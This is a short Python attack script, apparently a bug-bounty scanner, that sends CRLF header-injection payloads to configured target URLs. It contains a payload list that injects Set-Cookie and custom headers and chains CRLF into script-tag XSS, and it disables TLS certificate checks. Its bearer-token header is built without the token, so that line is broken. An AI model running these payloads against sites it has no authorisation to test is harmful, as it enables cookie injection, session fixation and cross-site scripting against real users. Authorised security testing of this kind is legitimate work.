#!/usr/bin/env python3
"""CRLF injection — header injection via URL path and parameters."""
import requests, json
requests.packages.urllib3.disable_warnings()

TARGET_URLS = []
COOKIES     = ""
TOKEN       = ""

CRLF_PAYLOADS = [
    "%0d%0aSet-Cookie:hunter_crlf=injected",
    "%0aSet-Cookie:hunter_crlf=injected",
    "%0d%0aX-Hunter:injected",
    "\r\nSet-Cookie:hunter_crlf=injected",
    "%E5%98%8D%E5%98%8ASet-Cookie:hunter_crlf=injected",  # unicode CRLF
    "%0d%0a%0d%0a<script>alert(1)</script>",               # CRLF + XSS
]

session = requests.Session()
session.verify = False
if COOKIES:
    for kv in COOKIES.split(";"):
        kv = kv.strip()
        if "=" in kv:
            k, v = kv.split("=", 1)
            session.cookies.set(k.strip(), v.strip())

headers = {}
if TOKEN:
    headers["Authorization"] = f"Bearer "

findings = []
for base_url in TARGET_URLS:
    for payload in CRLF_PAYLOADS:
        test_url = base_url.rstrip("/") + "/" + payload
        try:
            r = session.get(test_url, headers=headers,
                            allow_redirects=False, timeout=8)
            resp_headers_str = str(dict(r.headers))
            if "hunter_crlf" in resp_headers_str or "X-Hunter" in resp_headers_str:
                findings.append({"url": test_url, "payload": payload,
                                 "headers": dict(r.headers), "severity": "HIGH"})
                print(f"[CRLF] {test_url}")
        except Exception:
            pass

print(json.dumps({"findings": findings}))
